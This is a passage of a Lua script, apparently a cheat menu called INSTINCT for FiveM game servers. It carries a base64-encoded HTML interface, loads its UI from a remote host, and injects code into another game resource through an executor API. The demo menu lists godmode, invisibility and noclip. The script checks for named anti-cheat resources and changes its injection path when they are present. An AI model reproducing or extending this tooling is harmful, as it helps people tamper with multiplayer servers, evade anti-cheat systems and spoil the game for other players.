25zdCB2YWx1ZUZvciA9IChuYW1lKSA9PiB7CiAgICBzd2l0Y2ggKG5hbWUpIHsKICAgICAgY2FzZSAiU2hvb3QgV2VhcG9uIjogcmV0dXJuIHBpY2soRlJFRUNBTS53ZWFwb25zLCBmLndlYXBvbik7CiAgICAgIGNhc2UgIlNob290IFZlaGljbGUiOiByZXR1cm4gcGljayhGUkVFQ0FNLnZlaGljbGVzLCBmLnZlaGljbGUpOwogICAgICBjYXNlICJNYXAgRGVzdHJveWVyIjogcmV0dXJuIHBpY2soRlJFRUNBTS5tYXBzLCBmLm1hcCk7CiAgICAgIGNhc2UgIlNwYXduIE9iamVjdCI6IHJldHVy" ..
    "biBwaWNrKEZSRUVDQU0ub2JqZWN0cywgZi5vYmplY3QpOwogICAgICBkZWZhdWx0OiByZXR1cm4gbnVsbDsKICAgIH0KICB9OwogIGVscy5mY09wdHMuaW5uZXJIVE1MID0gRlJFRUNBTS5vcHRpb25zLm1hcCgobmFtZSwgaSkgPT4gewogICAgY29uc3QgdiA9IHZhbHVlRm9yKG5hbWUpOwogICAgY29uc3Qgb24gPSBpID09PSBmLmhvdmVyID8gIiBvbiIgOiAiIjsKICAgIGNvbnN0IGsgPSB2ICE9PSBudWxsCiAgICAgID8gYDxzcGFuIGNsYXNzPSJrIj48Yj5RPC9iPiAke2VzYyh2KX0gPGI+RTwvYj48L3NwYW4+YAogICAgICA6IGA8c3BhbiBjbGFzcz0iayI+JHtuYW1lID09PSAiRGVmYXVsdCIgPyAiIiA6ICJFTlRFUiJ9PC9zcGFuPmA7CiAgICByZXR1cm4gYDxkaXYgY2xhc3M9ImZvcHQke29ufSI+PHNwYW4+JHtlc2MobmFtZSl9PC9zcGFuPiR7a308L2Rpdj5gOwogIH0pLmpvaW4oIiIpOwp9CgovKiDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZAKICAgS0VZQk9BUkQgTU9EQUwgKyBUT0FTVFMKICAg4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQICovCmZ1bmN0aW9uIHJlbmRlcktleWJvYXJkKCkgewogIGVscy5rYi5jbGFzc0xpc3QudG9nZ2xlKCJoaWRkZW4iLCAhUy5rYi52aXNpYmxlKTsKICBlbHMuc2NyaW0uY2xhc3NMaXN0LnRvZ2dsZSgiaGlkZGVuIiwgIVMua2IudmlzaWJsZSk7CiAgaWYgKCFTLmtiLnZpc2libGUpIHJldHVybjsKICBlbHMua2JUaXRsZS50ZXh0Q29udGVudCA9IFMua2IudGl0bGUgfHwgIklucHV0IjsKICBlbHMua2JWYWx1ZS50ZXh0Q29udGVudCA9IFMua2IudmFsdWUgfHwgIiI7Cn0KCmNvbnN0IFRPQVNUX01BWCA9IDQ7CmZ1bmN0aW9uIG5vdGlmeSh0eXBlLCB0aXRsZSwgZGVzYywgZHVyYXRpb24pIHsKICBjb25zdCBsaWZlID0gTWF0aC5tYXgoMTIwMCwgTnVtYmVyKGR1cmF0aW9uKSB8fCAzMDAwKTsKICBjb25zdCB0ID0gZG9jdW1lbnQuY3JlYXRlRWxlbWVudCgiZGl2Iik7CiAgdC5jbGFzc05hbWUgPSBgdG9hc3QgJHtbInN1Y2Nlc3MiLCAiZXJyb3IiLCAiaW5mbyJdLmluY2x1ZGVzKHR5cGUpID8gdHlwZSA6ICJpbmZvIn1gOwogIHQuaW5uZXJIVE1MID0gYDxkaXYgY2xhc3M9InQiPiR7ZXNjKHRpdGxlIHx8ICJJTlNUSU5DVCIpfTwvZGl2PjxkaXYgY2xhc3M9ImQiPiR7ZXNjKGRlc2MgfHwgIiIpfTwvZGl2PgogICAgPGRpdiBjbGFzcz0iYmFyIiBzdHlsZT0iYW5pbWF0aW9uLWR1cmF0aW9uOiR7bGlmZX1tcyI+PC9kaXY+YDsKICBlbHMudG9hc3RzLmFwcGVuZENoaWxkKHQpOwogIHdoaWxlIChlbHMudG9hc3RzLmNoaWxkcmVuLmxlbmd0aCA+IFRPQVNUX01BWCkgZWxzLnRvYXN0cy5maXJzdEVsZW1lbnRDaGlsZC5yZW1vdmUoKTsKICBzZXRUaW1lb3V0KCgpID0+IHQucmVtb3ZlKCksIGxpZmUpOwp9CgovKiDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZAKICAgSU5HRVNUCiAgIOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkCAqLwpmdW5jdGlvbiBjbGFtcEluZGV4KHYsIGxlbikgewogIGNvbnN0IGkgPSBNYXRoLnJvdW5kKE51bWJlcih2KSk7CiAgaWYgKCFsZW4gfHwgIU51bWJlci5pc0Zpbml0" ..
    "ZShpKSkgcmV0dXJuIDA7CiAgcmV0dXJuIE1hdGgubWluKE1hdGgubWF4KGksIDApLCBsZW4gLSAxKTsKfQoKZnVuY3Rpb24gYXBwbHlFbGVtZW50cyhkLCBpc1Nob3cpIHsKICBjb25zdCBsaXN0ID0gQXJyYXkuaXNBcnJheShkLmVsZW1lbnRzKSA/IGQuZWxlbWVudHMgOiBbXTsKICBjb25zdCBzaWcgPSBzaWduYXR1cmUobGlzdCk7CiAgUy5lbGVtZW50cyA9IGxpc3Q7CiAgUy5pbmRleCA9IGNsYW1wSW5kZXgoZC5pbmRleCwgbGlzdC5sZW5ndGgpOwogIGlmIChBcnJheS5pc0FycmF5KGQucGF0aCkpIFMucGF0aCA9IGQucGF0aDsKCiAgaWYgKEFycmF5LmlzQXJyYXkoZC5jYXRlZ29yaWVzKSAmJiBkLmNhdGVnb3JpZXMubGVuZ3RoKSB7CiAgICBTLmNhdGVnb3JpZXMgPSBkLmNhdGVnb3JpZXM7CiAgICBTLmNhdGVnb3J5SW5kZXggPSBNYXRoLm1pbihNYXRoLm1heChNYXRoLnJvdW5kKE51bWJlcihkLmNhdGVnb3J5SW5kZXgpIHx8IDApLCAwKSwgZC5jYXRlZ29yaWVzLmxlbmd0aCAtIDEpOwogIH0gZWxzZSBpZiAoaXNTaG93KSB7CiAgICBTLmNhdGVnb3JpZXMgPSBudWxsOwogICAgUy5jYXRlZ29yeUluZGV4ID0gMDsKICB9CgogIHJlbmRlckNydW1icygpOwogIHJlbmRlclRhYnMoKTsKCiAgaWYgKHNpZyAhPT0gUy5zaWcpIHsKICAgIFMuc2lnID0gc2lnOwogICAgcmVuZGVyU3RydWN0dXJlKCk7CiAgfSBlbHNlIHsKICAgIHBhdGNoKCk7CiAgfQp9CgpmdW5jdGlvbiBoYW5kbGUoZCkgewogIGlmICghZCB8fCB0eXBlb2YgZCAhPT0gIm9iamVjdCIpIHJldHVybjsKCiAgc3dpdGNoIChkLmFjdGlvbikgewogICAgY2FzZSAic2hvd1VJIjogewogICAgICBpZiAodHlwZW9mIGQudXNlcm5hbWUgPT09ICJzdHJpbmciICYmIGQudXNlcm5hbWUpIGVscy51bmFtZS50ZXh0Q29udGVudCA9IGQudXNlcm5hbWU7CiAgICAgIGlmICh0eXBlb2YgZC5leHBpcmF0aW9uID09PSAic3RyaW5nIiAmJiBkLmV4cGlyYXRpb24pIGVscy51RXhwLnRleHRDb250ZW50ID0gZC5leHBpcmF0aW9uOwogICAgICBpZiAoZC52aXNpYmxlID09PSBmYWxzZSkgewogICAgICAgIFMudmlzaWJsZSA9IGZhbHNlOwogICAgICAgIGVscy5tZW51LmNsYXNzTGlzdC5hZGQoImhpZGRlbiIpOwogICAgICAgIHJldHVybjsKICAgICAgfQogICAgICBhcHBseUVsZW1lbnRzKGQsIHRydWUpOwogICAgICBTLnZpc2libGUgPSB0cnVlOwogICAgICBlbHMubWVudS5jbGFzc0xpc3QucmVtb3ZlKCJoaWRkZW4iKTsKICAgICAgYnJlYWs7CiAgICB9CgogICAgY2FzZSAidXBkYXRlRWxlbWVudHMiOgogICAgICBhcHBseUVsZW1lbnRzKGQsIGZhbHNlKTsKICAgICAgYnJlYWs7CgogICAgY2FzZSAia2V5ZG93biI6CiAgICAgIFMuaW5kZXggPSBjbGFtcEluZGV4KGQuaW5kZXgsIFMuZWxlbWVudHMubGVuZ3RoKTsKICAgICAgcGF0Y2goKTsKICAgICAgYnJlYWs7CgogICAgY2FzZSAic2hvd05vdGlmaWNhdGlvbiI6CiAgICAgIG5vdGlmeShkLnR5cGUsIGQudGl0bGUsIGQuZGVzYywgZC5kdXJhdGlvbik7CiAgICAgIGJyZWFrOwoKICAgIGNhc2UgInVwZGF0ZUtleWJvYXJkIjoKICAgICAgUy5rYi52aXNpYmxlID0gZC52aXNpYmxlICE9PSBmYWxzZTsKICAgICAgaWYgKHR5cGVvZiBkLnRpdGxlID09PSAic3RyaW5nIikgUy5rYi50aXRsZSA9IGQudGl0bGU7CiAgICAgIFMua2IudmFsdWUgPSB0eXBlb2YgZC52YWx1ZSA9PT0gInN0cmluZyIgPyBkLnZhbHVlIDogIiI7CiAgICAgIHJlbmRlcktleWJvYXJkKCk7CiAgICAgIGJyZWFrOwoKICAgIGNhc2UgInNjcm9sbCI6IHsKICAgICAgY29uc3QgbiA9IEZSRUVDQU0ub3B0aW9ucy5sZW5ndGg7CiAgICAgIFMuZnJlZWNhbS5ob3ZlciA9IGQuZGlyZWN0aW9uID09PSAiZG93biIKICAgICAgICA/IChTLmZyZWVjYW0uaG92ZXIgKyAxKSAlIG4KICAgICAgICA6IChTLmZyZWVjYW0uaG92ZXIgLSAxICsgbikgJSBuOwogICAgICByZW5kZXJGcmVlY2FtKCk7CiAgICAgIGJyZWFrOwogICAgfQoKICAgIGNhc2UgInVwZGF0ZVdlYXBvbiI6ICBTLmZyZWVjYW0ud2VhcG9uICA9IE51bWJlcihkLmluZGV4KSB8fCAxOyByZW5kZXJGcmVlY2FtKCk7IGJyZWFrOwogICAgY2FzZSAidXBkYXRlVmVoaWNsZSI6IFMuZnJlZWNhbS52ZWhpY2xlID0gTnVtYmVyKGQuaW5kZXgpIHx8IDE7IHJlbmRlckZyZWVjYW0oKTsgYnJlYWs7CiAgICBjYXNlICJ1cGRhdGVNYXAiOiAgICAgUy5mcmVlY2FtLm1hcCAgICAgPSBOdW1iZXIoZC5pbmRleCkgfHwgMTsgcmVuZGVyRnJlZWNh" ..
    "bSgpOyBicmVhazsKICAgIGNhc2UgInVwZGF0ZU9iamVjdCI6ICBTLmZyZWVjYW0ub2JqZWN0ICA9IE51bWJlcihkLmluZGV4KSB8fCAxOyByZW5kZXJGcmVlY2FtKCk7IGJyZWFrOwoKICAgIGNhc2UgImRpc3BsYXlGcmVlY2FtIjoKICAgICAgUy5mcmVlY2FtLnZpc2libGUgPSBkLnZpc2libGUgIT09IGZhbHNlOwogICAgICBpZiAoUy5mcmVlY2FtLnZpc2libGUpIHsKICAgICAgICBTLmZyZWVjYW0ud2VhcG9uICA9IE51bWJlcihkLndlYXBvbkluZGV4KSAgfHwgUy5mcmVlY2FtLndlYXBvbjsKICAgICAgICBTLmZyZWVjYW0udmVoaWNsZSA9IE51bWJlcihkLnZlaGljbGVJbmRleCkgfHwgUy5mcmVlY2FtLnZlaGljbGU7CiAgICAgICAgUy5mcmVlY2FtLm1hcCAgICAgPSBOdW1iZXIoZC5tYXBJbmRleCkgICAgIHx8IFMuZnJlZWNhbS5tYXA7CiAgICAgICAgUy5mcmVlY2FtLm9iamVjdCAgPSBOdW1iZXIoZC5vYmplY3RJbmRleCkgIHx8IFMuZnJlZWNhbS5vYmplY3Q7CiAgICAgICAgcmVuZGVyRnJlZWNhbSgpOwogICAgICB9CiAgICAgIGVscy5mcmVlY2FtLmNsYXNzTGlzdC50b2dnbGUoImhpZGRlbiIsICFTLmZyZWVjYW0udmlzaWJsZSk7CiAgICAgIGJyZWFrOwogIH0KfQoKLyog4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQCiAgIEJSSURHRSDigJQgZXZlcnkgY2hhbm5lbCBhIE1hY2hvL0NFRiBEVUkgbWlnaHQgdXNlCiAgIOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkCAqLwpmdW5jdGlvbiBpbmdlc3QocmF3KSB7CiAgbGV0IGQgPSByYXc7CiAgaWYgKHR5cGVvZiBkID09PSAic3RyaW5nIikgeyB0cnkgeyBkID0gSlNPTi5wYXJzZShkKTsgfSBjYXRjaCB7IHJldHVybjsgfSB9CiAgaWYgKGQgJiYgdHlwZW9mIGQgPT09ICJvYmplY3QiICYmIHR5cGVvZiBkLmRhdGEgPT09ICJzdHJpbmciKSB7IHRyeSB7IGQgPSBKU09OLnBhcnNlKGQuZGF0YSk7IH0gY2F0Y2ggeyByZXR1cm47IH0gfQogIGhhbmRsZShkKTsKfQoKd2luZG93LmFkZEV2ZW50TGlzdGVuZXIoIm1lc3NhZ2UiLCAoZSkgPT4gaW5nZXN0KGUuZGF0YSkpOwpkb2N1bWVudC5hZGRFdmVudExpc3RlbmVyKCJtZXNzYWdlIiwgKGUpID0+IGluZ2VzdChlLmRhdGEpKTsKd2luZG93LmFkZEV2ZW50TGlzdGVuZXIoImR1aU1lc3NhZ2UiLCAoZSkgPT4gaW5nZXN0KGUuZGV0YWlsKSk7CndpbmRvdy5hZGRFdmVudExpc3RlbmVyKCJkdWktbWVzc2FnZSIsIChlKSA9PiBpbmdlc3QoZS5kZXRhaWwpKTsKd2luZG93LmFkZEV2ZW50TGlzdGVuZXIoIm1hY2hvTWVzc2FnZSIsIChlKSA9PiBpbmdlc3QoZS5kZXRhaWwpKTsKd2luZG93Lm9uRHVpTWVzc2FnZSA9IGluZ2VzdDsKd2luZG93LkhhbmRsZUR1aU1lc3NhZ2UgPSBpbmdlc3Q7CndpbmRvdy5kdWlNZXNzYWdlID0gaW5nZXN0Owp3aW5kb3cuX19kdWlNZXNzYWdlID0gaW5nZXN0OwoKaWYgKHR5cGVvZiB3aW5kb3cuTWFjaG9HZXREdWlNZXNzYWdlID09PSAiZnVuY3Rpb24iKSB7CiAgc2V0SW50ZXJ2YWwoKCkgPT4gewogICAgbGV0IG0gPSBudWxsOwogICAgdHJ5IHsgbSA9IHdpbmRvdy5NYWNob0dldER1aU1lc3NhZ2UoKTsgfSBjYXRjaCB7IHJldHVybjsgfQogICAgaWYgKG0pIGluZ2VzdChtKTsKICB9LCAxNik7Cn0KCi8qIOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkAogICBERU1PIOKAlCBvcGVuIGluZGV4Lmh0bWw/ZGVtbyBpbiBhIGJyb3dzZXIKICAg4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ" ..
    "4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQICovCmlmIChsb2NhdGlvbi5zZWFyY2guaW5jbHVkZXMoImRlbW8iKSkgewogIGNvbnN0IHBsYXllciA9IHsgbGFiZWw6ICJQbGF5ZXIiLCB0YWJzOiBbCiAgICB7IHR5cGU6ICJkaXZpZGVyIiwgbGFiZWw6ICJDb3JlIiB9LAogICAgeyB0eXBlOiAic2xpZGVyIiwgbGFiZWw6ICJIZWFsdGgiLCBkZXNjOiAiU2V0IHlvdXIgaGVhbHRoIHRvIHRoZSBkZXNpcmVkIGFtb3VudC4iLCBpY29uOiAicGgtcGVyc29uIiwgdmFsdWU6IDEwMCwgbWluOiAwLCBtYXg6IDEwMCwgc3RlcDogMSB9LAogICAgeyB0eXBlOiAic2xpZGVyLWNoZWNrYm94IiwgbGFiZWw6ICJBcm1vdXIiLCBkZXNjOiAiQXJtb3VyIGFtb3VudCwgcmUtYXBwbGllZCBhdXRvbWF0aWNhbGx5LiIsIGljb246ICJwaC1wZXJzb24iLCB2YWx1ZTogNjAsIG1pbjogMCwgbWF4OiAxMDAsIHN0ZXA6IDUsIGNoZWNrZWQ6IHRydWUgfSwKICAgIHsgdHlwZTogImJ1dHRvbiIsIGxhYmVsOiAiSGVhbCAmIEFybW9yIiwgZGVzYzogIlJlZmlsbCBoZWFsdGggYW5kIGFybW91ciB0byBtYXhpbXVtLiIsIGljb246ICJwaC1wZXJzb24iIH0sCiAgICB7IHR5cGU6ICJjaGVja2JveCIsIGxhYmVsOiAiR29kbW9kZSIsIGRlc2M6ICJJZ25vcmUgaW5jb21pbmcgZGFtYWdlLiIsIGljb246ICJwaC11c2VyIiwgY2hlY2tlZDogdHJ1ZSB9LAogICAgeyB0eXBlOiAic2Nyb2xsYWJsZSIsIGxhYmVsOiAiUmV2aXZlIiwgZGVzYzogIkNob29zZSB0aGUgcmV2aXZlIGJhY2tlbmQuIiwgaWNvbjogInBoLXBlcnNvbiIsIHZhbHVlOiAxLCB2YWx1ZXM6IFsiTmF0aXZlIiwgIlNjcmlwdCJdIH0sCiAgICB7IHR5cGU6ICJzY3JvbGxhYmxlLWNoZWNrYm94IiwgbGFiZWw6ICJJbnZpc2liaWxpdHkiLCBkZXNjOiAiVG9nZ2xlIGludmlzaWJpbGl0eSB3aXRoIGEgYmFja2VuZC4iLCBpY29uOiAicGgtZ2xvYmUiLCB2YWx1ZTogMiwgdmFsdWVzOiBbIk5hdGl2ZSIsICJTY3JpcHQiLCAiU3RhdGViYWciXSwgY2hlY2tlZDogZmFsc2UgfSwKICAgIHsgdHlwZTogImNoZWNrYm94IiwgbGFiZWw6ICJOb2NsaXAiLCBkZXNjOiAiVGhpcyBtb2R1bGUgaGFzIGJlZW4gZGlzYWJsZWQgZHVlIHRvIGhpZ2ggZGV0ZWN0aW9uIHJhdGVzLiIsIGljb246ICJwaC1jYXIiLCBsb2NrZWQ6IHRydWUgfQogIF19OwoKICBjb25zdCB2ZWhpY2xlID0geyBsYWJlbDogIlZlaGljbGUiLCB0YWJzOiBbCiAgICB7IHR5cGU6ICJzdWJNZW51IiwgbGFiZWw6ICJTcGF3biBWZWhpY2xlIiwgZGVzYzogIk9wZW4gdGhlIHZlaGljbGUgc3Bhd25lci4iLCBpY29uOiAicGgtY2FyIiB9LAogICAgeyB0eXBlOiAiYnV0dG9uIiwgbGFiZWw6ICJSZXBhaXIgVmVoaWNsZSIsIGRlc2M6ICJGaXggdGhlIGN1cnJlbnQgdmVoaWNsZS4iLCBpY29uOiAicGgtY2FyIiB9LAogICAgeyB0eXBlOiAiYnV0dG9uIiwgbGFiZWw6ICJEZWxldGUgVmVoaWNsZSIsIGRlc2M6ICJSZW1vdmUgdGhlIGN1cnJlbnQgdmVoaWNsZS4iLCBpY29uOiAicGgtY2FyIiB9CiAgXX07CgogIGluZ2VzdCh7IGFjdGlvbjogInNob3dVSSIsIHZpc2libGU6IHRydWUsIHVzZXJuYW1lOiAicHJvZGlneSIsIGV4cGlyYXRpb246ICJMaWZldGltZSIsCiAgICBlbGVtZW50czogcGxheWVyLnRhYnMsIGluZGV4OiAyLCBwYXRoOiBbIlNlbGYgT3B0aW9ucyIsICJQbGF5ZXIiXSwKICAgIGNhdGVnb3JpZXM6IFtwbGF5ZXIsIHZlaGljbGVdLCBjYXRlZ29yeUluZGV4OiAwIH0pOwogIGluZ2VzdCh7IGFjdGlvbjogInNob3dOb3RpZmljYXRpb24iLCB0eXBlOiAic3VjY2VzcyIsIHRpdGxlOiAiSU5TVElOQ1QiLCBkZXNjOiAiRFVJIGJyaWRnZSBvbmxpbmUuIiwgZHVyYXRpb246IDYwMDAgfSk7CiAgaW5nZXN0KHsgYWN0aW9uOiAiZGlzcGxheUZyZWVjYW0iLCB2aXNpYmxlOiB0cnVlLCB3ZWFwb25JbmRleDogMiwgdmVoaWNsZUluZGV4OiAxLCBtYXBJbmRleDogMywgb2JqZWN0SW5kZXg6IDEgfSk7Cn0KPC9zY3JpcHQ+CjwvYm9keT4KPC9odG1sPgo="

DUI_URI = "data:text/html;base64," .. DUI_URI

DUI_URI = "data:text/html;base64," .. DUI_URI

-- Primary host. "" = use only the inline payload.
local DUI_REMOTE = "https://tuswrld.xyz/dui/"

function INSTINCT:Initialize()
    DUI = nil

    local url = (DUI_REMOTE ~= "" and DUI_REMOTE) or DUI_URI
    local ok, handle = pcall(MachoCreateDui, url)
    if ok and handle then
        DUI = handle
    elseif DUI_REMOTE ~= "" then
        local ok2, fallback = pcall(MachoCreateDui, DUI_URI)
        if ok2 and fallback then
            DUI = fallback
        end
    end

    if DUI then
        pcall(MachoShowDui, DUI)
        self:Debug("green", "DUI Created & Initialized Successfully!")
        self:FlushOutbox()
    else
        self:Debug("red", "Failed to Create DUI")
    end
end


function INSTINCT:HideUI(keepState)
    if keepState then
        LastUIState = {
            currentMenu = CurrentMenu,
            hoveredIndex = HoveredIndex,
            menuStack = MenuStack,
            menuLabelStack = MenuLabelStack,
            currentCategories = CurrentCategories,
            currentCategoryIndex = CurrentCategoryIndex
        }
    else
        LastUIState = nil
    end

    IsVisible = false
    self:SendMessage({ action = "keydown", index = 0 })
    self:SendMessage({ action = "showUI", visible = false, index = 0 })
end

function INSTINCT:ShowUI()
    IsVisible = true

    if LastUIState then
        CurrentMenu = LastUIState.currentMenu
        HoveredIndex = LastUIState.hoveredIndex
        MenuStack = LastUIState.menuStack
        MenuLabelStack = LastUIState.menuLabelStack
        CurrentCategories = LastUIState.currentCategories
        CurrentCategoryIndex = LastUIState.currentCategoryIndex
        LastUIState = nil
    else
        HoveredIndex = 1
        CurrentMenu = ActiveMenu
        CurrentCategories = nil
        CurrentCategoryIndex = 1
        MenuStack = {}
        MenuLabelStack = {}
    end

    local payload = {
        action = "showUI",
        visible = true,
        elements = CurrentMenu,
        index = HoveredIndex - 1,
        path = self:GetMenuPath(),
        username = Username or "Instinct",
        expiration = ExpDate or "Never"
    }

    if CurrentCategories and #CurrentCategories > 0 then
        payload.categories = CurrentCategories
        payload.categoryIndex = CurrentCategoryIndex - 1
    end

    self:SendMessage(payload)
end

function INSTINCT:IsShiftHeld()
    return ShiftHolding
end

MachoOnKeyDown(function(vk)
    if vk == 0x10 or vk == 0xA0 or vk == 0xA1 then
        ShiftHolding = true
    end
end)

MachoOnKeyUp(function(vk)
    if vk == 0x10 or vk == 0xA0 or vk == 0xA1 then
        ShiftHolding = false
    end
end)

local CurrentKeyboardInput = nil

local function KeyboardInput(Title, Value, OnConfirm, InputType)
    if CurrentKeyboardInput then return end

    CurrentKeyboardInput = {
        title = Title,
        buffer = Value or "",
        maxLength = 32,
        onConfirm = OnConfirm,
        type = InputType or "typeable",
        closeable = InputType == "keybind" and false or true,
        active = true
    }

    MachoSendDuiMessage(DUI, json.encode({
        action = "updateKeyboard",
        visible = true,
        title = Title,
        value = CurrentKeyboardInput.buffer
    }))

    if GetResourceState("rryban_secure") == "started" then
        -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(true, false) sendMenuMessage('setDebugMode') ]])
    elseif GetResourceState("Eminence") == "started" then
        -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(true, false) sendMenuMessage('setDebugMode') ]])
    elseif GetResourceState("AegisX") == "started" then
        -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(true, false) sendMenuMessage('setDebugMode') ]])
    elseif GetResourceState("cfx-praryo-kernel") == "started" then
        -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(true, false) sendMenuMessage('setDebugMode') ]])
    elseif GetResourceState("amari-utils") == "started" then
        -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(true, false) sendMenuMessage('setDebugMode') ]])
    else
        MachoInjectResourceRaw("monitor", [[ SetNuiFocus(true, false) sendMenuMessage('setDebugMode') ]])
    end
    -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(true, false) sendMenuMessage('setDebugMode') ]])

    Wait(250)
    INSTINCT:HideUI(true)
    MenuOpenable = false
end


MachoOnKeyDown(function(vk)
    if not CurrentKeyboardInput or not CurrentKeyboardInput.active then return end

    if vk == 0x0D then -- Enter
        CurrentKeyboardInput.active = false
        MachoSendDuiMessage(DUI, json.encode({ action = "updateKeyboard", visible = false }))
        if CurrentKeyboardInput.onConfirm then
            CurrentKeyboardInput.onConfirm(CurrentKeyboardInput.buffer)
        end

        if GetResourceState("rryban_secure") == "started" then
            -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(false, false) sendMenuMessage('setGameName') ]])
        elseif GetResourceState("Eminence") == "started" then
            -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(false, false) sendMenuMessage('setGameName') ]])
        elseif GetResourceState("AegisX") == "started" then
            -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(false, false) sendMenuMessage('setGameName') ]])
        elseif GetResourceState("cfx-praryo-kernel") == "started" then
            -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(false, false) sendMenuMessage('setGameName') ]])
        elseif GetResourceState("amari-utils") == "started" then
            -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(false, false) sendMenuMessage('setGameName') ]])
        else
            MachoInjectResourceRaw("monitor", [[ SetNuiFocus(false, false) sendMenuMessage('setGameName') ]])
        end
    
        CurrentKeyboardInput = nil
        MenuOpenable = true
        return
    elseif vk == 0x08 then -- Backspace
        if CurrentKeyboardInput.type == "typeable" then
            CurrentKeyboardInput.buffer = CurrentKeyboardInput.buffer:sub(1, -2)
        else
            CurrentKeyboardInput.buffer = ""
        end
    elseif vk == 0x1B then -- Escape
        if not CurrentKeyboardInput.closeable then
            return
        end

        if GetResourceState("rryban_secure") == "started" then
           -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(false, false) sendMenuMessage('setGameName') ]])
        elseif GetResourceState("Eminence") == "started" then
            -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(false, false) sendMenuMessage('setGameName') ]])
        elseif GetResourceState("AegisX") == "started" then
            -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(false, false) sendMenuMessage('setGameName') ]])
        elseif GetResourceState("cfx-praryo-kernel") == "started" then
            -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(false, false) sendMenuMessage('setGameName') ]])
        elseif GetResourceState("amari-utils") == "started" then
            -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(false, false) sendMenuMessage('setGameName') ]])
        else
            MachoInjectResourceRaw("monitor", [[ SetNuiFocus(false, false) sendMenuMessage('setGameName') ]])
        end

        CurrentKeyboardInput.active = false
        MachoSendDuiMessage(DUI, json.encode({ action = "updateKeyboard", visible = false }))
